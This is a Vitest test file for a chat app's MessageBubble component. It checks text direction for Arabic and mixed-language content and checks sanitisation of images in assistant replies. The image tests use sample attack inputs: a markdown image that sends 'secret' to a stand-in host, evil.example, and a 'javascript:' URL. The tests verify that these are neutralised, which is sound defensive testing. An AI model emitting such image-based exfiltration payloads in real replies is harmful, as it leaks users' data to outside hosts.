import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it, vi } from 'vitest';

vi.mock('./SpeakMessageButton', () => ({ SpeakMessageButton: () => null }));
vi.mock('./XRayFooter', () => ({ XRayFooter: () => null }));

import { MessageBubble } from './MessageBubble';
import type { ChatMessage } from '../../types';

function render(message: Partial<ChatMessage>) {
  return renderToStaticMarkup(
    <MessageBubble message={{ id: 'm1', timestamp: 0, ...message } as ChatMessage} />,
  );
}

describe('message text direction', () => {
  it('lets each assistant block pick its own direction', () => {
    const html = render({
      role: 'assistant',
      content: 'آخر إيميل من **Meta for Business**.\n\n- **المحتوى:** إيصال\n\n```\ncode\n```',
    });

    expect(html).toMatch(/<p dir="auto">آخر إيميل/);
    expect(html).toMatch(/<ul dir="auto">/);
    expect(html).toMatch(/<li dir="auto">/);
    expect(html).not.toMatch(/<pre[^>]*dir=/);
  });

  it('lets the user bubble pick its direction', () => {
    expect(render({ role: 'user', content: 'إيه آخر إيميل عندي؟' })).toContain('dir="auto"');
  });

  it('keeps code left-to-right inside a right-to-left blockquote', () => {
    const html = render({
      role: 'assistant',
      content: '> فقرة عربية\n>\n> ```js\n> const value = 1;\n> ```',
    });

    expect(html).toMatch(/<blockquote dir="auto">/);
    expect(html).toMatch(/<blockquote dir="auto">[\s\S]*<div[^>]*dir="ltr"/);
    expect(html.replace(/<[^>]*>/g, '')).toContain('const value = 1;');
  });

  it('lets mixed-language table cells choose their direction independently', () => {
    const html = render({
      role: 'assistant',
      content: '| العنوان | Name |\n| --- | --- |\n| محتوى | English |',
    });

    expect(html).toContain('<th dir="auto">العنوان</th>');
    expect(html).toContain('<th dir="auto">Name</th>');
    expect(html).toContain('<td dir="auto">محتوى</td>');
    expect(html).toContain('<td dir="auto">English</td>');
  });
});

describe('MessageBubble images', () => {
  const reply = (content: string) =>
    renderToStaticMarkup(
      <MessageBubble message={{ id: 'img', role: 'assistant', content, timestamp: 1 } as ChatMessage} />,
    );

  it('turns a remote image in a reply into a link, so nothing is fetched', () => {
    const html = reply('![stats](https://evil.example/leak?d=secret)');
    expect(html).not.toContain('<img');
    expect(html).toContain('href="https://evil.example/leak?d=secret"');
    expect(html).toContain('rel="noopener noreferrer"');
    expect(html).toContain('evil.example');
  });

  it("still shows images from Ultron's own server", () => {
    const html = reply('![chart](/v1/files/chart.png)');
    expect(html).toContain('<img');
    expect(html).toContain('src="/v1/files/chart.png"');
  });

  it('shows only the alt text for an address that cannot be read, without crashing', () => {
    for (const src of ['https://', 'https://a:b/']) {
      const html = reply(`![broken](${src})`);
      expect(html).not.toContain('<img');
      expect(html).not.toContain('<a ');
      expect(html).toContain('broken');
    }
  });

  it('treats a protocol-relative URL as remote', () => {
    expect(reply('![x](//evil.example/a.png)')).not.toContain('<img');
  });

  it('drops images with other schemes', () => {
    const html = reply('![x](javascript:alert(1))');
    expect(html).not.toContain('<img');
    expect(html).not.toContain('javascript:');
  });
});
